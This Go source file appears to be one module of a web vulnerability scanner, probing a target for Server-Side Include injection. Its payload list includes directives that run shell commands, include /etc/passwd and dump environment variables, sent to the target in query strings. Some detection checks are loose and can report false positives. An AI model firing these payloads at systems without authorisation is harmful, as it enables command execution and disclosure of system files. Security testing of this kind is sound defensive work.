package scanner

import (
	"fmt"
	"net/http"
	"strings"
	"time"
)

type SSIResult struct {
	URL        string `json:"url"`
	Payload    string `json:"payload"`
	Detected   bool   `json:"detected"`
	Evidence   string `json:"evidence,omitempty"`
	Executable bool   `json:"executable,omitempty"`
}

var ssiPaths = []string{
	"/", "/index.shtml", "/index.stm", "/index.asp",
	"/test.shtml", "/test.stm", "/test.shtm",
	"/docs/test.shtml", "/includes/",
	"/cgi-bin/", "/stats/",
}

var ssiPayloads = []string{
	"<!--#echo var=\"DATE_LOCAL\" -->",
	"<!--#echo var=\"SERVER_SOFTWARE\" -->",
	"<!--#printenv -->",
	"<!--#exec cmd=\"ls\" -->",
	"<!--#exec cgi=\"/cgi-bin/test-cgi\" -->",
	"<!--#include virtual=\"/etc/passwd\" -->",
	"<!--#fsize virtual=\"/\" -->",
	"<!--#flastmod virtual=\"/\" -->",
	"<!--#set var=\"foo\" value=\"bar\" -->",
}

func DetectSSI(target string, timeout int) []SSIResult {
	var results []SSIResult
	client := &http.Client{
		Timeout: time.Duration(timeout) * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	baseURL := strings.TrimSuffix(target, "/")
	seen := make(map[string]bool)

	for _, path := range ssiPaths {
		for _, payload := range ssiPayloads {
			key := path + "|" + payload
			if seen[key] {
				continue
			}
			seen[key] = true

			testURL := baseURL + path
			if !strings.Contains(path, ".shtml") && !strings.Contains(path, ".stm") && !strings.Contains(path, ".asp") {
				testURL = testURL + "?ssi=" + payload
			}

			req, _ := http.NewRequest("GET", testURL, nil)
			req.Header.Set("User-Agent", "Mozilla/5.0")

			resp, err := client.Do(req)
			if err != nil {
				continue
			}

			body := make([]byte, 4096)
			n, _ := resp.Body.Read(body)
			resp.Body.Close()
			bodyStr := string(body[:n])

			detected := false
			evidence := ""
			executable := false

			if strings.Contains(bodyStr, "DATE_LOCAL") || strings.Contains(bodyStr, "SERVER_SOFTWARE") {
				detected = true
				evidence = "SSI directive echo'd in response (not executed)"
			}

			if strings.Contains(bodyStr, "<!--#") {
				detected = true
				evidence = "Unprocessed SSI directive in response"
			}

			if strings.Contains(bodyStr, "root:x:0:0") || strings.Contains(bodyStr, "uid=") {
				detected = true
				executable = true
				evidence = "SSI command execution achieved (ls/passwd content reflected)"
			}

			if strings.Contains(bodyStr, "Apache") || strings.Contains(bodyStr, "Server:") {
				if strings.Contains(payload, "SERVER_SOFTWARE") && strings.Contains(bodyStr, "Apache") {
					detected = true
					executable = true
					evidence = "SSI echo executed: SERVER_SOFTWARE reflects server info"
				}
			}

			if strings.Contains(bodyStr, "cgi-bin") && strings.Contains(payload, "printenv") {
				detected = true
				executable = true
				evidence = "SSI printenv executed: environment variables exposed"
			}

			if strings.Contains(bodyStr, "_=_") && strings.Contains(payload, "set var") {
				detected = true
				evidence = "SSI set executed"
			}

			if detected {
				results = append(results, SSIResult{
					URL:        testURL,
					Payload:    payload,
					Detected:   true,
					Evidence:   evidence,
					Executable: executable,
				})
				break
			}
		}
		if len(results) > 0 {
			break
		}
	}

	if len(results) == 0 {
		for _, path := range ssiPaths {
			if strings.HasSuffix(path, ".shtml") || strings.HasSuffix(path, ".stm") || strings.HasSuffix(path, ".shtm") {
				testURL := baseURL + path
				req, _ := http.NewRequest("GET", testURL, nil)
				req.Header.Set("User-Agent", "Mozilla/5.0")
				resp, err := client.Do(req)
				if err == nil {
					if resp.StatusCode != 404 {
						results = append(results, SSIResult{
							URL:      testURL,
							Detected: true,
							Evidence: fmt.Sprintf("SSI extension file exists (status %d)", resp.StatusCode),
						})
					}
					resp.Body.Close()
				}
			}
		}
	}

	return results
}
